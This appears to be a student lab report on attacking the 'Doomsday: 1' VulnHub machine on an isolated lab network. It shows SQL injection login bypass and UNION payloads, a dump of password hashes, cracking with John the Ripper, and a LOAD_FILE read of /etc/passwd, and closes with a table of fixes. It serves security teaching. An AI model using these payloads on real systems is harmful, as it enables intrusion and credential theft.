# Lab 8: Vulnerability Assessment & Exploitation — Doomsday: 1

**Individual Lab Report | Boot2Root Vulnerability Assessment (VulnHub)**

| | |
|---|---|
| **Name** | Muhammad Imran Zafri bin Mohd Suhaini |
| **Class / Group** | L01-B03 |
| **Student ID** | 52215226113 |

> **Target VM:** [Doomsday: 1](https://www.vulnhub.com/entry/doomsday-1,413/) by c0rruptedb1t
> **Scenario:** The Stheno Corporation is running a "Doomsday Device" on a countdown. The task is to assess the machine, find a way in, and ultimately disable the device and retrieve the flag from `http://192.168.56.105/flag.php`.
> **Status:** This report covers the assessment from initial access through the discovery of an arbitrary file-read vulnerability. The final stages (gaining a shell, privilege escalation, and disabling the device) are documented as *work in progress*.

---

## 1. Objective

The goal of this lab is to carry out a structured vulnerability assessment against a deliberately vulnerable target, following a proper methodology rather than random attempts. The phases are:

1. Set up an isolated lab network.
2. Discover the target and map its open services (scanning).
3. Enumerate each service to find weaknesses.
4. Identify and exploit the vulnerabilities found.
5. Use the access gained to reach the scenario objective.

This is a **Vulnerability Analysis** exercise: each exploit is used to *prove* a weakness is real, and every step is tied back to the underlying vulnerability that made it possible.

---

## 2. Lab Environment Setup

Both the attacker (Kali Linux) and the two Doomsday VMs run inside VirtualBox on an **isolated host-only network**, so the vulnerable machine cannot reach the internet. The target requires the exact addressing below.

| Setting | Value |
|---|---|
| Host-only adapter | `192.168.56.1` / `255.255.255.0` |
| DHCP server | `192.168.56.100`, range `.101`–`.254` |
| Target (Doomsday Server) | `192.168.56.105` |
| Control Server | `192.168.56.107` |

![Figure 1: Host-only network and DHCP configuration](evidence/fig01-network-config.png)
*Figure 1: The VirtualBox host-only adapter set to `192.168.56.1/24` with DHCP enabled (server `.100`, range `.101`–`.254`). This matches the addressing the target's firewall expects.*

**Explanation:** Both Doomsday VMs must be powered on at the same time for the scenario to work. Keeping everything on a host-only network ensures the vulnerable machine is contained and cannot be reached from outside the lab.

---

## 3. Phase 1 — Host Discovery

Before scanning ports, I confirmed the target was reachable from Kali.

```
ping -c 3 192.168.56.105
```

![Figure 2: Successful ping to the target](evidence/fig02-ping.png)
*Figure 2: The target replies to ICMP with 0% packet loss, confirming network connectivity.*

**Explanation:** A successful ping confirms the lab network is correctly configured and the target is live before any scanning begins.

---

## 4. Phase 2 — Port & Service Scanning

I scanned the target with Nmap for open ports, service versions, and default scripts.

```
nmap -sV -sC 192.168.56.105
```

![Figure 3: Nmap service scan results](evidence/fig03-nmap.png)
*Figure 3: Nmap identifies three open ports behind a strict firewall (97 ports filtered).*

| Port | Service | Version | Notes |
|---|---|---|---|
| 22/tcp | SSH | OpenSSH 7.9p1 (Debian) | Remote login — no credentials yet |
| 80/tcp | HTTP | Apache 2.4.38 | Web server — main attack surface |
| 110/tcp | POP3 | *custom / unrecognised* | A home-made mail service; Nmap could not fingerprint it |

**Explanation:** Three services are exposed. Port 80 (the website) is the obvious starting point. Port 110 is interesting because Nmap could not identify it — a sign it is a custom-built service, which often means it is less hardened. The large number of "filtered" ports shows the machine has an aggressive firewall.

---

## 5. Phase 3 — Web Enumeration

### 5.1 The website

```
curl -i http://192.168.56.105/
```

![Figure 4: The Stheno Corporation website](evidence/fig04-homepage.png)
*Figure 4: The homepage is a "Stheno Corporation" page with a countdown to the Doomsday Device activating.*

**Explanation:** The site is a themed countdown page. Reviewing its source showed the countdown is handled entirely in the browser (client-side JavaScript), so the timer itself is not a vulnerability — just part of the scenario.

### 5.2 Directory listing (Information Disclosure)

```
curl -s http://192.168.56.105/resources/
```

![Figure 5: Directory listing enabled on /resources/](evidence/fig05-resources-listing.png)
*Figure 5: The `/resources/` folder has **directory listing enabled**, exposing every file inside it.*

**Explanation:** The server is misconfigured to list the full contents of the `/resources/` folder. This is an **Information Disclosure** weakness — it should be disabled, because it tells an attacker exactly what files exist. (The fonts and images here were checked for hidden data and confirmed clean, so they are not relevant to the assessment.)

### 5.3 Discovering a hidden login page

The target's firewall blocks automated directory scanners (e.g. Gobuster), but normal `curl` requests are allowed. I used `curl` to check for common pages, which bypasses the filter:

```
for p in admin login mail panel webmail backup config index.php; do
  echo -n "$p -> "; curl -s -o /dev/null -w "%{http_code}\n" "http://192.168.56.105/$p"
done
```

![Figure 6: Hidden /login page discovered](evidence/fig06-login-found.png)
*Figure 6: `login` returns HTTP 301 (a redirect), revealing a hidden `/login/` directory that the scanner could not find.*

```
curl -iL http://192.168.56.105/login/
```

![Figure 7: The Stheno Corporation Login Portal](evidence/fig07-login-portal.png)
*Figure 7: The hidden login portal — a PHP form that posts a username and password to `index.php`.*

**Explanation:** By using `curl` instead of a scanner, I got past the firewall and found a hidden **login portal**. A custom login form that checks credentials against a database is a prime target for SQL injection.

---

## 6. Phase 4 — SQL Injection

### 6.1 Authentication bypass

I tested the login form with a classic SQL injection payload in the username field:

```
Username: ' OR 1=1-- -
Password: x
```

![Figure 8: SQL injection bypasses the login](evidence/fig08-sqli-bypass.png)
*Figure 8: The injection logs in successfully as **Administrator** without a valid password, and reveals a new "Query Email" admin feature.*

**Explanation:** The form builds its database query directly from what the user types. The payload `' OR 1=1-- -` closes the username value and adds a condition (`OR 1=1`) that is **always true**, so the query returns a valid row and logs us in. The `-- -` comments out the rest of the original query. This is a textbook **authentication bypass** via SQL injection.

### 6.2 A second injection point

The admin page has a "Query Email" box that looks up a user's email address.

![Figure 9: Query Email returns a user's email from the database](evidence/fig09-query-email.png)
*Figure 9: Querying `admin` returns `admin@stheno.org`, confirming this feature reads from the database.*

I confirmed this field is also injectable:

```
admin'-- -
```

![Figure 10: Injection confirmed on the Query Email field](evidence/fig10-sqli-confirm.png)
*Figure 10: Adding `'-- -` after the username still returns the correct result, proving the input is placed directly into a SQL query.*

**Explanation:** The "Query Email" box is a **second SQL injection point**. Because the single quote and comment did not break the result, we know our input is being inserted straight into the query — which means we can rewrite the query to pull out any data we want.

### 6.3 Dumping the database (UNION injection)

Using a one-column `UNION` injection, I extracted the database structure and then the credentials.

**List the table:**
```
' UNION SELECT group_concat(table_name) FROM information_schema.tables WHERE table_schema=database()-- -
```

![Figure 11: Database table enumeration](evidence/fig11-table.png)
*Figure 11: The database contains one table: `users`.*

**List the columns:**
```
' UNION SELECT group_concat(column_name) FROM information_schema.columns WHERE table_name='users'-- -
```

![Figure 12: Column enumeration of the users table](evidence/fig12-columns.png)
*Figure 12: The `users` table includes `username`, `password`, `accountType`, and `email`.*

**Dump the usernames and passwords:**
```
' UNION SELECT group_concat(username,0x3a,password) FROM users-- -
```

![Figure 13: Full credential dump](evidence/fig13-cred-dump.png)
*Figure 13: Every username and its password hash extracted from the database.*

**Explanation:** A `UNION` injection lets us attach our own `SELECT` to the original query so its results are shown on the page. I first queried the database's own catalogue (`information_schema`) to learn the table and column names, then dumped every account. The passwords are stored as **unsalted MD5 hashes** — a serious weakness, because unsalted MD5 is fast and easy to crack. The extracted accounts were:

```
SOP          : 342156c488b0c89d77cbaf1072a2d429
ella         : 7f910055eaaaaa1677adda066aa8feb1
cory         : e89905cc9033d572a9be54a1cd5e46f2
robert       : a125a6b2a71e23adc002ac7fbe1a1042
jason        : b221dfc17a7f6fe3e9c12136e87b5ec5
james        : 1a3b9584d244c575b2001543b95735e0
christopher  : 7608b29a768bbf4c9787341a9f6c19f6
admin        : bf1a7aeafa06d484cc8629c2b29681b5
```

---

## 7. Phase 5 — Password Cracking

I saved the hashes to a file and cracked them with John the Ripper using the `rockyou` wordlist.

```
john --format=raw-md5 --wordlist=/usr/share/wordlists/rockyou.txt hashes.txt
john --format=raw-md5 --show hashes.txt
```

![Figure 14: John the Ripper cracks a password](evidence/fig14-john-crack.png)
*Figure 14: John cracks robert's hash (`a125a6b2...`) to the password **`dexter`**.*

**Explanation:** Because the hashes are unsalted MD5, John matches them against common passwords very quickly. Robert's password cracked to `dexter`, giving us a valid set of credentials: **`robert : dexter`**.

---

## 8. Phase 6 — Accessing the Mail Service (POP3)

The cracked credentials did not work on SSH, which told me they belong to the mail/web system, not a Linux account. I used them on the custom POP3 service (port 110).

```
nc -nv 192.168.56.105 110
USER robert
PASS dexter
LIST
RETR 1   (repeated for each message)
```

![Figure 15: Reading robert's mailbox over POP3](evidence/fig15-pop3-mail.png)
*Figure 15: Logged into robert's mailbox, revealing several internal emails containing sensitive information.*

**Explanation:** The `robert:dexter` credentials successfully authenticated to the POP3 mail server, letting me read his inbox. The emails leaked several pieces of sensitive information:

- A **door code**: `7589`
- A **temporary login password** for the "remote development software": `E3!fBv$3`
- A **zip password**: `5Ve4QVgqrtmCbBfwWDh6QyTz3baLf6`
- A reference to a **"Main Controller" source-code attachment**

This is a **Sensitive Information Disclosure** issue — credentials and access codes should never be sent in plain-text email.

---

## 9. Phase 7 — Arbitrary File Read (LOAD_FILE)

I used the SQL injection to read files directly from the server's filesystem with MySQL's `LOAD_FILE()` function.

```
' UNION SELECT LOAD_FILE('/etc/passwd')-- -
```

![Figure 16: Reading /etc/passwd through SQL injection](evidence/fig16-loadfile-passwd.png)
*Figure 16: The contents of `/etc/passwd` read through the injection, revealing the real Linux user accounts.*

**Explanation:** Because the database user has file privileges, the SQL injection can be escalated into an **arbitrary file read**. Reading `/etc/passwd` revealed the real system accounts that can log in (shell `/bin/bash`):

- `stheno` (UID 1000)
- `developer` (UID 1001, *"Stheno Software Engineer"*)

The `developer` account matches the "remote development software" mentioned in robert's email — making it the most likely target for the next stage.

---

## 10. Summary of Vulnerabilities Found

| # | Vulnerability | Location | Risk | Recommended Fix |
|---|---|---|---|---|
| 1 | SQL Injection (auth bypass) | `/login/` login form | Critical | Use parameterised queries (prepared statements) |
| 2 | SQL Injection (data extraction) | "Query Email" feature | Critical | Parameterise queries; apply least-privilege DB account |
| 3 | Arbitrary File Read | SQLi + `LOAD_FILE()` | High | Remove `FILE` privilege from the web DB user; set `secure_file_priv` |
| 4 | Weak password storage | `users` table | High | Store passwords as salted hashes (bcrypt/Argon2), not MD5 |
| 5 | Information Disclosure | `/resources/` directory listing | Medium | Disable directory listing (`Options -Indexes`) |
| 6 | Sensitive data in email | POP3 mailbox | Medium | Never send passwords/codes in plain-text email |

---

## 11. Work Remaining (to be completed)

- **Gaining a shell:** read the application source via `LOAD_FILE()` to find the correct login for the `developer`/`stheno` accounts, and retrieve the "Main Controller" attachment (using the recovered zip password).
- **Privilege escalation:** enumerate for a path to `root` (sudo rules, SUID binaries, cron jobs).
- **Objective:** disable the Doomsday device and retrieve the flag from `http://192.168.56.105/flag.php`.

---

## 12. Tools Used

Nmap · curl · John the Ripper · Netcat · MySQL `LOAD_FILE` / `information_schema` · Firefox

---

## 13. References

1. VulnHub — *Doomsday: 1*. https://www.vulnhub.com/entry/doomsday-1,413/
2. Nmap Reference Guide. https://nmap.org/book/man.html
3. OWASP — *SQL Injection*. https://owasp.org/www-community/attacks/SQL_Injection
4. PortSwigger Web Security Academy — *SQL injection*. https://portswigger.net/web-security/sql-injection
5. PortSwigger — *SQL injection UNION attacks*. https://portswigger.net/web-security/sql-injection/union-attacks
6. OWASP — *Testing for Directory Traversal / File Inclusion & Information Disclosure*. https://owasp.org/www-project-web-security-testing-guide/
7. MySQL Documentation — *String Functions (`LOAD_FILE`)*. https://dev.mysql.com/doc/refman/8.0/en/string-functions.html#function_load-file
8. Openwall — *John the Ripper*. https://www.openwall.com/john/
9. OWASP — *Password Storage Cheat Sheet*. https://cheatsheetseries.owasp.org/cheatsheets/Password_Storage_Cheat_Sheet.html
